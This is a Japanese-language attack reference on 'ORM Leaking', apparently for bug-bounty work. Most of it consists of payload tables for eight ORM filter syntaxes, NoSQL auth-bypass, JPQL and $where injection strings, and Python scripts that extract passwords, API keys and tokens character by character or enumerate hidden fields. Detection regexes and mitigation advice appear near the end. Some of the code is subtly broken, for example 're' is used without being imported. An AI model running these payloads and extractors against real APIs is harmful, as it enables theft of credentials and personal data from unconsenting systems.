# ORM Leaking 攻撃パターンリファレンス

PortSwigger Top 10 Web Hacking Techniques of 2025 #2。
ORM (Object-Relational Mapping) のフィルタ/検索/ソート機能を悪用し、
本来アクセスできないデータベースフィールドの値を抽出する攻撃クラス。

SQLi が減少する中、ORM Leaking は新たな主要攻撃クラスとして急浮上。
多くのフレームワークがフィルタパラメータをそのまま WHERE 句に展開するため、
開発者が意図しないフィールドへのフィルタリングが可能になる。

---

## 1. ORM 別のフィルタ構文

### 1A. Sequelize (Node.js)

**フィルタ構文:**

```
GET /api/users?filter[field][operator]=value
GET /api/users?where[field][operator]=value
```

**全演算子一覧:**

| 演算子 | 意味 | ペイロード例 |
|--------|------|-------------|
| `eq` | 等しい | `filter[password][eq]=admin123` |
| `ne` | 等しくない | `filter[role][ne]=user` |
| `gt` | より大きい | `filter[salary][gt]=100000` |
| `lt` | より小さい | `filter[created_at][lt]=2025-01-01` |
| `gte` | 以上 | `filter[age][gte]=18` |
| `lte` | 以下 | `filter[score][lte]=50` |
| `like` | LIKE | `filter[email][like]=%25@admin%25` |
| `notLike` | NOT LIKE | `filter[name][notLike]=%25test%25` |
| `in` | IN | `filter[status][in][0]=active&filter[status][in][1]=pending` |
| `notIn` | NOT IN | `filter[role][notIn][0]=admin` |
| `between` | BETWEEN | `filter[price][between][0]=0&filter[price][between][1]=100` |
| `overlap` | OVERLAP (PostgreSQL) | `filter[tags][overlap][0]=secret` |
| `contains` | CONTAINS (PostgreSQL) | `filter[data][contains]={"key":"value"}` |
| `startsWith` | 前方一致 | `filter[password][startsWith]=a` |
| `endsWith` | 後方一致 | `filter[password][endsWith]=z` |
| `substring` | 部分一致 | `filter[secret_token][substring]=abc` |
| `regexp` | 正規表現 | `filter[api_key][regexp]=^sk-` |
| `iLike` | ILIKE (大小無視) | `filter[email][iLike]=%25ADMIN%25` |
| `notILike` | NOT ILIKE | `filter[role][notILike]=%25guest%25` |
| `any` | ANY (PostgreSQL配列) | `filter[permissions][any]=admin` |
| `col` | カラム参照 | `filter[password][eq][col]=username` |

**Boolean-based 抽出の HTTP リクエスト例:**

```http
# パスワードの1文字目を特定
GET /api/users?filter[email][eq]=admin@example.com&filter[password][startsWith]=a HTTP/1.1
Host: target.example.com
Authorization: Bearer eyJ...

# レスポンス: 200 + results: [1件] → 'a' が正解
# レスポンス: 200 + results: [0件] → 'a' は不正解、次の文字を試行
```

**Sequelize v6+ での Op シンボル形式:**

```
# 一部の実装では Op シンボルのキーをそのまま受け付ける
GET /api/users?where[password][$like]=a%25
GET /api/users?where[password][$startsWith]=a
GET /api/users?where[password][$regexp]=^admin
```

---

### 1B. Django ORM (Python)

**フィルタ構文:**

```
GET /api/users?field__lookuptype=value
```

**全ルックアップ一覧:**

| ルックアップ | 意味 | ペイロード例 |
|-------------|------|-------------|
| `exact` | 完全一致 | `?password__exact=admin123` |
| `iexact` | 大小無視完全一致 | `?email__iexact=ADMIN@EXAMPLE.COM` |
| `contains` | 部分一致 (LIKE %x%) | `?password__contains=pass` |
| `icontains` | 部分一致 (大小無視) | `?secret__icontains=KEY` |
| `startswith` | 前方一致 | `?password__startswith=a` |
| `istartswith` | 前方一致 (大小無視) | `?token__istartswith=SK` |
| `endswith` | 後方一致 | `?password__endswith=123` |
| `iendswith` | 後方一致 (大小無視) | `?api_key__iendswith=XYZ` |
| `gt` | より大きい | `?salary__gt=100000` |
| `gte` | 以上 | `?created_at__gte=2025-01-01` |
| `lt` | より小さい | `?balance__lt=0` |
| `lte` | 以下 | `?failed_logins__lte=0` |
| `in` | IN | `?role__in=admin,superuser` |
| `range` | BETWEEN | `?id__range=1,100` |
| `regex` | 正規表現 | `?password__regex=^[a-z]{8}$` |
| `iregex` | 正規表現 (大小無視) | `?email__iregex=^admin` |
| `isnull` | NULL判定 | `?mfa_secret__isnull=False` |
| `date` | 日付部分 | `?created_at__date=2025-01-15` |
| `year` | 年 | `?created_at__year=2025` |

**Django REST Framework (DRF) での filter_backends:**

```http
# django-filter 経由
GET /api/users/?password__startswith=a&ordering=password

# DRF SearchFilter (デフォルトでは部分一致)
GET /api/users/?search=admin@

# DRF OrderingFilter
GET /api/users/?ordering=password
GET /api/users/?ordering=-password  # 降順
```

**リレーション経由のフィルタ (ダブルアンダースコア):**

```http
# ユーザー → プロフィール → 秘密の質問回答
GET /api/users/?profile__secret_answer__startswith=a

# ユーザー → 組織 → 管理者のメール
GET /api/users/?organization__admin__email__contains=@

# ユーザー → 認証情報 → APIキー
GET /api/users/?auth_credentials__api_key__startswith=sk-
```

---

### 1C. ActiveRecord (Ruby on Rails) + Ransack

**Ransack フィルタ構文:**

```
GET /api/users?q[field_predicate]=value
```

**全述語 (predicate) 一覧:**

| 述語 | 意味 | ペイロード例 |
|------|------|-------------|
| `_eq` | 等しい | `q[password_eq]=admin123` |
| `_not_eq` | 等しくない | `q[role_not_eq]=user` |
| `_cont` | 部分一致 | `q[password_cont]=pass` |
| `_not_cont` | 含まない | `q[email_not_cont]=@test` |
| `_start` | 前方一致 | `q[password_start]=a` |
| `_not_start` | 前方不一致 | `q[password_not_start]=x` |
| `_end` | 後方一致 | `q[password_end]=123` |
| `_not_end` | 後方不一致 | `q[password_not_end]=xyz` |
| `_lt` | より小さい | `q[salary_lt]=50000` |
| `_lteq` | 以下 | `q[age_lteq]=17` |
| `_gt` | より大きい | `q[balance_gt]=1000000` |
| `_gteq` | 以上 | `q[score_gteq]=100` |
| `_in` | IN | `q[status_in][]=active&q[status_in][]=admin` |
| `_not_in` | NOT IN | `q[role_not_in][]=banned` |
| `_matches` | LIKE | `q[email_matches]=%25admin%25` |
| `_does_not_match` | NOT LIKE | `q[name_does_not_match]=%25test%25` |
| `_true` | TRUE | `q[is_admin_true]=1` |
| `_false` | FALSE | `q[mfa_enabled_false]=1` |
| `_null` | NULL | `q[deleted_at_null]=1` |
| `_not_null` | NOT NULL | `q[api_key_not_null]=1` |
| `_present` | 値が存在 | `q[ssn_present]=1` |
| `_blank` | 値が空 | `q[mfa_secret_blank]=1` |

**Ransack ソート:**

```http
GET /api/users?q[s]=password+asc
GET /api/users?q[s]=password+desc
GET /api/users?q[s][]=password+asc&q[s][]=email+desc
```

**Ransack リレーション経由:**

```http
GET /api/users?q[organization_admin_password_cont]=pass
GET /api/users?q[credentials_api_key_start]=sk-
```

---

### 1D. Prisma (Node.js/TypeScript)

**フィルタ構文:**

```
GET /api/users?where={"field":{"operator":"value"}}
```

**全演算子一覧:**

| 演算子 | 意味 | ペイロード例 |
|--------|------|-------------|
| `equals` | 等しい | `where={"password":{"equals":"admin123"}}` |
| `not` | 等しくない | `where={"role":{"not":"user"}}` |
| `contains` | 部分一致 | `where={"password":{"contains":"pass"}}` |
| `startsWith` | 前方一致 | `where={"password":{"startsWith":"a"}}` |
| `endsWith` | 後方一致 | `where={"password":{"endsWith":"123"}}` |
| `gt` | より大きい | `where={"salary":{"gt":100000}}` |
| `gte` | 以上 | `where={"age":{"gte":18}}` |
| `lt` | より小さい | `where={"balance":{"lt":0}}` |
| `lte` | 以下 | `where={"score":{"lte":50}}` |
| `in` | IN | `where={"status":{"in":["active","admin"]}}` |
| `notIn` | NOT IN | `where={"role":{"notIn":["user"]}}` |
| `mode` | 大小無視 | `where={"email":{"contains":"ADMIN","mode":"insensitive"}}` |

**Prisma のリレーション展開 (include/select):**

```http
# include でリレーションのデータを取得
GET /api/users?include={"credentials":true}
GET /api/users?include={"organization":{"include":{"admin":true}}}

# select で特定フィールドのみ取得 (機密フィールドも指定可能)
GET /api/users?select={"password":true,"mfa_secret":true}

# ネスト
GET /api/users?include={"organization":{"include":{"admin":{"select":{"password":true}}}}}
```

---

### 1E. TypeORM (Node.js/TypeScript)

**フィルタ構文:**

```
GET /api/users?field=value
GET /api/users?field.operator=value
```

**演算子一覧:**

| 演算子 | 意味 | ペイロード例 |
|--------|------|-------------|
| (direct) | 等しい | `?password=admin123` |
| `.like` | LIKE | `?password.like=a%25` |
| `.ilike` | ILIKE | `?email.ilike=%25ADMIN%25` |
| `.between` | BETWEEN | `?salary.between=100000,200000` |
| `.in` | IN | `?role.in=admin,superuser` |
| `.any` | ANY | `?tags.any=secret` |
| `.isNull` | NULL判定 | `?deleted_at.isNull=true` |
| `.not` | NOT | `?role.not=user` |
| `.lessThan` | < | `?balance.lessThan=0` |
| `.moreThan` | > | `?salary.moreThan=100000` |

**TypeORM の relations 展開:**

```http
GET /api/users?relations=credentials
GET /api/users?relations[]=credentials&relations[]=organization
GET /api/users?join=credentials.apiKeys
```

---

### 1F. Hibernate/JPA (Java/Kotlin)

**Spring Data JPA + QueryDSL/Specifications:**

```http
# Spring Data REST
GET /api/users?password=admin123
GET /api/users/search/findByPasswordStartingWith?prefix=a

# QueryDSL (Predicate) 経由
GET /api/users?password=admin123&role=admin

# Criteria API 経由 (パラメータがそのまま渡される場合)
GET /api/users?search=password:admin*

# JPQL インジェクション (フィルタ文字列がJPQLに埋め込まれる場合)
GET /api/users?search=test' OR '1'='1
GET /api/users?sort=password,(SELECT CASE WHEN (1=1) THEN name ELSE email END)
```

**Spring Data REST の projection 悪用:**

```http
# 通常は公開フィールドのみ
GET /api/users/1

# projection を指定して非公開フィールドを取得
GET /api/users/1?projection=full
GET /api/users/1?projection=admin

# excerpt projection が定義されている場合
GET /api/users?projection=withCredentials
```

---

### 1G. Mongoose (MongoDB / Node.js)

**MongoDB クエリオペレータ:**

```http
# $regex (正規表現)
GET /api/users?password[$regex]=^a
GET /api/users?password[$regex]=^a&password[$options]=i

# $gt / $lt (比較)
GET /api/users?password[$gt]=
GET /api/users?password[$ne]=null
GET /api/users?password[$exists]=true

# $in
GET /api/users?role[$in][0]=admin&role[$in][1]=superuser

# $where (JavaScript 実行 — 非常に危険)
GET /api/users?$where=this.password.startsWith('a')

# NoSQL インジェクション (認証バイパス)
POST /api/login
{"username":"admin","password":{"$gt":""}}

# Prototype Pollution 経由
POST /api/users/search
{"__proto__":{"isAdmin":true}}
```

**Mongoose の populate (リレーション展開):**

```http
GET /api/users?populate=credentials
GET /api/users?populate=organization.admin
GET /api/users?populate[path]=credentials&populate[select]=apiKey+secret
```

---

### 1H. SQLAlchemy (Python)

**Flask-SQLAlchemy + Flask-RESTX/Marshmallow:**

```http
# フィルタパラメータ (カスタム実装が多い)
GET /api/users?filter[password][like]=a%25
GET /api/users?q=password.startswith("a")

# SQLAlchemy Core 式がそのまま渡される場合
GET /api/users?filter=password=='admin123'
GET /api/users?order_by=password

# マーシャリングで機密フィールドが露出
GET /api/users?fields=id,email,password,api_key
```

---

## 2. Boolean-based 抽出手法

### 2A. 1文字ずつの抽出アルゴリズム

```
フローチャート:

開始
  │
  ▼
target_field = "password"
known_prefix = ""
charset = "abcdefghijklmnopqrstuvwxyz0123456789!@#$%^&*()"
  │
  ▼
┌─────────────────────────────┐
│ for each char in charset:   │
│   query = startsWith(       │
│     known_prefix + char     │
│   )                         │
│   send request              │
│   if results > 0:           │
│     known_prefix += char    │ ──→ 文字確定、次のループへ
│     break                   │
│   else:                     │
│     continue                │ ──→ 次の文字を試行
│                             │
│ if no char matched:         │
│   抽出完了                   │ ──→ 終了
└─────────────────────────────┘
```

**実装 (Python):**

```python
import requests
import string
import time
import urllib.parse

def extract_field_boolean(
    base_url: str,
    target_email: str,
    target_field: str,
    orm_type: str,
    headers: dict,
    charset: str = None,
    rate_limit: float = 0.5,
) -> str:
    """Boolean-based フィールド値抽出"""

    if charset is None:
        charset = string.ascii_lowercase + string.digits + string.punctuation

    extracted = ""
    max_length = 128

    for position in range(max_length):
        found = False
        for char in charset:
            attempt = extracted + char

            # ORM別のペイロード構築
            if orm_type == "sequelize":
                params = {
                    f"filter[email][eq]": target_email,
                    f"filter[{target_field}][startsWith]": attempt,
                }
            elif orm_type == "django":
                params = {
                    "email__exact": target_email,
                    f"{target_field}__startswith": attempt,
                }
            elif orm_type == "ransack":
                params = {
                    "q[email_eq]": target_email,
                    f"q[{target_field}_start]": attempt,
                }
            elif orm_type == "prisma":
                import json
                params = {
                    "where": json.dumps({
                        "email": {"equals": target_email},
                        target_field: {"startsWith": attempt},
                    })
                }
            elif orm_type == "mongoose":
                params = {
                    "email": target_email,
                    f"{target_field}[$regex]": f"^{re.escape(attempt)}",
                }
            else:
                raise ValueError(f"Unsupported ORM: {orm_type}")

            resp = requests.get(base_url, params=params, headers=headers)
            time.sleep(rate_limit)  # レートリミット遵守

            # レスポンス解析
            try:
                data = resp.json()
                result_count = len(data.get("results", data.get("data", [])))
            except Exception:
                result_count = 0

            if result_count > 0:
                extracted += char
                found = True
                print(f"[+] {target_field}[{position}] = '{char}' → extracted: '{extracted}'")
                break

        if not found:
            print(f"[*] Extraction complete: {target_field} = '{extracted}'")
            break

    return extracted

# 使用例
password = extract_field_boolean(
    base_url="https://target.example.com/api/users",
    target_email="admin@example.com",
    target_field="password",
    orm_type="sequelize",
    headers={"Authorization": "Bearer eyJ..."},
)
```

### 2B. タイミングベースの抽出

フィルタ結果がレスポンスに反映されない場合でも、レスポンス時間の差異から情報を推測可能。

```python
import time
import statistics

def extract_field_timing(
    base_url: str,
    target_field: str,
    orm_type: str,
    headers: dict,
    threshold_ms: float = 50,
    samples: int = 5,
) -> str:
    """タイミングベースのフィールド値抽出"""

    extracted = ""
    charset = string.ascii_lowercase + string.digits

    for position in range(64):
        found = False
        for char in charset:
            attempt = extracted + char
            times = []

            for _ in range(samples):
                # LIKE クエリは一致するレコードがある場合に
                # わずかにレスポンスが遅い (インデックスの有無による)
                if orm_type == "django":
                    params = {f"{target_field}__startswith": attempt}

                start = time.time()
                resp = requests.get(base_url, params=params, headers=headers)
                elapsed = (time.time() - start) * 1000  # ms
                times.append(elapsed)

            avg_time = statistics.mean(times)
            baseline_times = []

            # ベースライン (存在しない文字列)
            for _ in range(samples):
                params = {f"{target_field}__startswith": "ZZZZZZZZNONEXISTENT"}
                start = time.time()
                resp = requests.get(base_url, params=params, headers=headers)
                elapsed = (time.time() - start) * 1000
                baseline_times.append(elapsed)

            baseline_avg = statistics.mean(baseline_times)

            if avg_time - baseline_avg > threshold_ms:
                extracted += char
                found = True
                print(f"[+] Timing diff: {avg_time:.1f}ms vs {baseline_avg:.1f}ms → '{char}'")
                break

        if not found:
            break

    return extracted
```

### 2C. レスポンスカウントベースの抽出

```python
def extract_field_count(
    base_url: str,
    target_field: str,
    orm_type: str,
    headers: dict,
) -> str:
    """レスポンスのレコード数でフィールド値を推測"""

    extracted = ""
    charset = string.printable.strip()

    for position in range(64):
        found = False

        for char in charset:
            attempt = extracted + char

            if orm_type == "sequelize":
                params = {f"filter[{target_field}][startsWith]": attempt}

            resp = requests.get(base_url, params=params, headers=headers)
            data = resp.json()

            # レスポンスのカウントを確認
            count = data.get("count", data.get("total", len(data.get("results", []))))

            if count > 0:
                extracted += char
                found = True
                print(f"[+] count={count} for prefix '{attempt}'")
                break

        if not found:
            break

    return extracted
```

---

## 3. リレーション展開攻撃

### 3A. include / populate / expand パラメータ

```http
# Sequelize (Node.js)
GET /api/users?include=credentials
GET /api/users?include[]=credentials&include[]=organization
GET /api/users?include=organization.admin
GET /api/users?include=organization.admin.credentials

# ActiveRecord (Rails)
GET /api/users?include=credentials
GET /api/users?includes[]=profile&includes[]=api_keys

# Prisma
GET /api/users?include={"credentials":true,"organization":{"include":{"admin":true}}}

# Django REST Framework (nested serializer)
GET /api/users?expand=credentials
GET /api/users?expand=credentials,organization.admin

# TypeORM
GET /api/users?relations=credentials
GET /api/users?relations[]=credentials&relations[]=organization.admin

# Mongoose
GET /api/users?populate=credentials
GET /api/users?populate[path]=credentials&populate[select]=apiKey secret

# JSON:API 仕様
GET /api/users?include=credentials,organization.admin
GET /api/users?include=credentials&fields[credentials]=api_key,secret
```

### 3B. サイドロード / Embedded リレーション

```http
# Ember.js / JSON:API サイドロード
GET /api/users?sideload=credentials,api_keys

# レスポンス例 (サイドロード):
{
  "data": [{"id": 1, "type": "users", "relationships": {"credentials": {"data": {"id": 10}}}}],
  "included": [
    {"id": 10, "type": "credentials", "attributes": {"api_key": "sk-live-...", "secret": "..."}}
  ]
}

# OData $expand
GET /api/users?$expand=Credentials,Organization($expand=Admin)

# HAL _embedded
GET /api/users?embed=credentials
```

### 3C. よく狙うリレーション名

```
# 認証・秘密情報
credentials, auth, authentication, tokens, api_keys,
secrets, keys, passwords, sessions, oauth_tokens

# ユーザー関連
owner, admin, creator, author, assignee, manager,
supervisor, approver, reviewer

# 組織関連
organization, company, team, department, workspace,
tenant, account, group

# 課金関連
billing, payment, subscription, invoice, credit_card,
bank_account, payout

# 設定
settings, preferences, configuration, config,
permissions, roles, access_control
```

---

## 4. ソートによるフィールド存在確認

### 4A. 基本手法

```http
# フィールドが存在する場合 → 200 OK (ソート結果が返る)
GET /api/users?sort=password HTTP/1.1
→ 200 OK

# フィールドが存在しない場合 → 400/500 (エラー)
GET /api/users?sort=nonexistent_field HTTP/1.1
→ 400 Bad Request / 500 Internal Server Error

# エラーメッセージからフィールド名を推測
→ "Unknown column 'nonexistent_field' in 'order clause'"
→ "Cannot sort by field: nonexistent_field. Available fields: id, email, name, password_hash, ..."
```

### 4B. ソートでの値推測 (比較ベース)

```http
# ソート順で値を推測
# password でソートし、既知のユーザーの位置から値の範囲を絞り込む

# 昇順
GET /api/users?sort=password&order=asc

# 結果:
# 1. alice → password が辞書順で最初
# 2. bob
# 3. charlie → password が辞書順で最後

# bob のパスワードは alice と charlie の間にある
```

### 4C. フィールド列挙の自動化

```python
def enumerate_fields(base_url: str, headers: dict) -> list:
    """ソートパラメータでDBフィールドを列挙"""

    # よくあるフィールド名の辞書
    common_fields = [
        # 基本
        "id", "uuid", "created_at", "updated_at", "deleted_at",
        # ユーザー
        "username", "email", "password", "password_hash", "password_digest",
        "name", "first_name", "last_name", "phone", "address",
        # 認証
        "role", "is_admin", "is_active", "is_verified", "is_superuser",
        "api_key", "api_secret", "access_token", "refresh_token",
        "mfa_secret", "totp_secret", "recovery_codes",
        "reset_token", "reset_token_expires",
        # 個人情報
        "ssn", "social_security_number", "date_of_birth", "dob",
        "credit_card", "card_number", "cvv", "bank_account",
        # 内部
        "internal_notes", "admin_notes", "flags", "score",
        "salary", "balance", "credits",
    ]

    existing_fields = []
    sort_params = ["sort", "order_by", "ordering", "sortBy", "sort_by"]

    for sort_param in sort_params:
        for field in common_fields:
            resp = requests.get(
                base_url,
                params={sort_param: field},
                headers=headers
            )

            if resp.status_code == 200:
                existing_fields.append(field)
                print(f"[+] Field exists: {field} (via {sort_param})")
            elif resp.status_code in (400, 422):
                # エラーメッセージからヒントを抽出
                error_text = resp.text
                if "available" in error_text.lower() or "valid" in error_text.lower():
                    print(f"[!] Error leak: {error_text[:200]}")

        if existing_fields:
            break  # 有効なソートパラメータが見つかった

    return existing_fields
```

---

## 5. 検出ロジック (仮説エンジン用)

### 5A. ORM Leaking 候補の検出

```python
def detect_orm_leak_candidates(request_log: list) -> list:
    """リクエストログからORM Leaking候補を検出"""

    candidates = []

    # 検出対象のパラメータパターン
    orm_patterns = {
        "sequelize": [
            r'filter\[.+\]\[.+\]',
            r'where\[.+\]\[.+\]',
            r'filter\[.+\]\[\$\w+\]',
        ],
        "django": [
            r'\w+__\w+',  # field__lookup
            r'ordering=',
            r'search=',
        ],
        "ransack": [
            r'q\[.+_(eq|cont|start|end|lt|gt|matches)\]',
        ],
        "prisma": [
            r'where=\{',
            r'include=\{',
            r'select=\{',
        ],
        "typeorm": [
            r'\w+\.(like|between|in|isNull|not|lessThan|moreThan)',
        ],
        "mongoose": [
            r'\w+\[\$\w+\]',  # field[$operator]
            r'populate=',
        ],
    }

    # 汎用フィルタパラメータ
    generic_filter_params = [
        "filter", "where", "query", "q", "search",
        "sort", "order", "order_by", "ordering", "sortBy",
        "include", "expand", "populate", "embed", "sideload",
        "fields", "select", "projection",
        "page", "limit", "offset",  # ページネーションは間接的証拠
    ]

    for entry in request_log:
        url = entry.get("url", "")
        params = entry.get("params", {})
        param_names = list(params.keys()) if isinstance(params, dict) else []

        # パラメータ名のチェック
        for param in param_names:
            for orm_name, patterns in orm_patterns.items():
                for pattern in patterns:
                    if re.search(pattern, param):
                        candidates.append({
                            "url": url,
                            "param": param,
                            "orm": orm_name,
                            "confidence": 0.80,
                            "type": "orm_filter_detected",
                        })

            # 汎用フィルタパラメータ
            if param.lower() in generic_filter_params:
                candidates.append({
                    "url": url,
                    "param": param,
                    "orm": "unknown",
                    "confidence": 0.50,
                    "type": "generic_filter_param",
                })

    return candidates
```

### 5B. ORM エラーメッセージのパターン

```python
# ORM特定に使えるエラーメッセージパターン
ORM_ERROR_PATTERNS = {
    "sequelize": [
        r"SequelizeValidationError",
        r"SequelizeDatabaseError",
        r"SequelizeEagerLoadingError",
        r"SequelizeUniqueConstraintError",
        r"Unknown column '.+' in 'where clause'",
        r"Association .+ not found",
        r"Invalid value .+ for .*\.Op\.",
    ],
    "django": [
        r"FieldError.*Cannot resolve keyword",
        r"django\.core\.exceptions\.FieldError",
        r"Cannot use .+ as a lookup",
        r"Unsupported lookup '.+' for",
        r"Related Field got invalid lookup",
        r"django\.db\.utils\.OperationalError",
    ],
    "rails_activerecord": [
        r"ActiveRecord::StatementInvalid",
        r"ActiveRecord::RecordNotFound",
        r"PG::UndefinedColumn",
        r"Ransack.*Invalid search term",
        r"Invalid sort criteria",
    ],
    "prisma": [
        r"PrismaClientValidationError",
        r"PrismaClientKnownRequestError",
        r"Unknown field .+ for",
        r"Invalid .+ field .+ of model",
        r"prisma\..*\.findMany",
    ],
    "typeorm": [
        r"EntityColumnNotFound",
        r"TypeORMError",
        r"QueryFailedError",
        r"No metadata for .+ was found",
    ],
    "mongoose": [
        r"MongoError",
        r"MongoServerError",
        r"CastError.*ObjectId",
        r"ValidationError.*Path",
        r"Cannot read propert.*of null",
    ],
    "hibernate": [
        r"org\.hibernate\.QueryException",
        r"org\.springframework\.dao",
        r"HibernateQueryException",
        r"could not resolve property",
        r"unexpected token",
    ],
    "sqlalchemy": [
        r"sqlalchemy\.exc\.OperationalError",
        r"sqlalchemy\.exc\.ProgrammingError",
        r"InvalidRequestError",
        r"NoResultFound",
        r"sa\.exc\.",
    ],
}

def identify_orm_from_error(error_message: str) -> dict:
    """エラーメッセージからORMを特定"""
    for orm_name, patterns in ORM_ERROR_PATTERNS.items():
        for pattern in patterns:
            if re.search(pattern, error_message, re.IGNORECASE):
                return {
                    "orm": orm_name,
                    "confidence": 0.90,
                    "matched_pattern": pattern,
                }
    return {"orm": "unknown", "confidence": 0.20}
```

### 5C. テクノロジースタックからの ORM 推測

```python
TECH_TO_ORM = {
    # フレームワーク → 使用される可能性の高い ORM
    "express": ["sequelize", "typeorm", "prisma", "mongoose"],
    "nestjs": ["typeorm", "prisma", "sequelize", "mongoose"],
    "next.js": ["prisma", "typeorm", "sequelize"],
    "django": ["django_orm"],
    "flask": ["sqlalchemy"],
    "fastapi": ["sqlalchemy", "tortoise"],
    "rails": ["activerecord"],
    "laravel": ["eloquent"],
    "spring": ["hibernate"],
    "asp.net": ["entity_framework"],

    # データベース → 対応ORM
    "postgresql": ["sequelize", "typeorm", "prisma", "django_orm", "activerecord", "sqlalchemy", "hibernate"],
    "mysql": ["sequelize", "typeorm", "prisma", "django_orm", "activerecord", "sqlalchemy", "hibernate", "eloquent"],
    "mongodb": ["mongoose", "prisma"],
    "sqlite": ["sequelize", "typeorm", "prisma", "django_orm", "activerecord", "sqlalchemy"],
}
```

---

## 6. テスト手順テンプレート

### Phase 1: ORM 特定

```
1. テクノロジースタックの確認
   ├─ HTTPレスポンスヘッダー (X-Powered-By, Server)
   ├─ Cookie 名 (connect.sid → Express, csrftoken → Django, _rails_session → Rails)
   ├─ エラーページのスタックトレース
   └─ JS バンドルのインポート名

2. フィルタパラメータの探査
   ├─ 既知のフィルタ構文を各ORM別に送信
   ├─ エラーメッセージからORM特定
   └─ レスポンス差異から有効な構文を特定

3. ORM バージョンの推測
   ├─ 特定のオペレータのサポート有無
   ├─ エラーメッセージのフォーマット
   └─ 既知の脆弱性バージョンとの照合
```

### Phase 2: フィルタ構文テスト

```
4. 基本フィルタの動作確認
   ├─ 公開フィールド (name, email) でフィルタが動作するか
   ├─ どの演算子が使えるか (eq, contains, startsWith, ...)
   └─ レスポンスのフォーマットを確認

5. 非公開フィールドへのフィルタ
   ├─ password, password_hash, api_key でフィルタ
   ├─ フィールドが存在するか → エラー差異で判定
   └─ フィルタが動作するか → レスポンス差異で判定
```

### Phase 3: フィールド列挙

```
6. ソートによるフィールド列挙
   ├─ sort=<field> で各フィールド名をテスト
   ├─ 200 → 存在, 400/500 → 不存在
   └─ エラーメッセージからの追加フィールド名取得

7. リレーション列挙
   ├─ include=<relation> で各リレーション名をテスト
   ├─ 認証/認可関連のリレーションを優先
   └─ ネストリレーションのテスト
```

### Phase 4: 機密フィールド抽出

```
8. Boolean-based 抽出
   ├─ startsWith で1文字ずつ抽出
   ├─ パスワードハッシュ、APIキー、トークンを優先
   └─ 抽出結果を検証 (ログインやAPI呼び出しで確認)

9. リレーション展開
   ├─ include/populate で認証情報テーブルのデータを取得
   ├─ ネストリレーション経由での管理者情報取得
   └─ サイドロード/フィールド選択での機密データ取得

10. レポート作成
    ├─ 抽出できたフィールドと値のリスト
    ├─ ビジネスインパクト (パスワード漏洩、APIキー漏洩等)
    └─ 修正推奨事項
```

---

## 7. 確信度と報奨金の傾向

### 確信度の算出

```python
def calculate_orm_leak_confidence(
    orm_identified: bool,
    filter_works: bool,
    sensitive_field_exists: bool,
    data_extracted: bool,
) -> float:
    """ORM Leaking 仮説の確信度"""

    if data_extracted:
        return 0.99  # 実際にデータ抽出できた
    elif sensitive_field_exists and filter_works:
        return 0.85  # フィルタが動作し、機密フィールドが存在
    elif filter_works:
        return 0.65  # フィルタは動作するが、機密フィールド未確認
    elif orm_identified:
        return 0.45  # ORMは特定できたが、フィルタ未テスト
    else:
        return 0.25  # フィルタパラメータの存在のみ
```

### 報奨金の傾向

```
ORM Leaking の報奨金レンジ:

パスワード/ハッシュの抽出:        $2,000 - $15,000
APIキー/トークンの抽出:          $1,500 - $10,000
PII (個人情報) の抽出:           $1,000 - $8,000
リレーション展開でのデータ漏洩:    $500 - $5,000
フィールド列挙のみ (抽出なし):     $200 - $1,000

重要: ビジネスインパクトを明確に示すことで報奨金が大きく変わる。
「パスワードハッシュを抽出し、そのハッシュをクラックして
 管理者アカウントへのログインに成功した」
→ 単なるフィールド列挙より 5-10x の報奨金
```

---

## 8. 防御策と修正推奨事項

レポート作成時に含めるべき修正推奨事項:

```
1. ホワイトリスト方式のフィルタリング
   - フィルタ可能なフィールドを明示的に定義
   - 全フィールドへのフィルタを許可しない

2. 機密フィールドの除外
   - password, api_key, token 等をフィルタ対象から除外
   - ソート対象からも除外

3. リレーション展開の制限
   - include/populate できるリレーションをホワイトリスト化
   - ネストの深さを制限 (最大2レベル等)

4. フィールド選択の制限
   - select/fields パラメータでアクセス可能なフィールドを制限
   - 機密フィールドは API レスポンスから常に除外

5. エラーメッセージの抑制
   - 本番環境ではスタックトレース/詳細エラーを非表示
   - 汎用的なエラーメッセージに統一
```
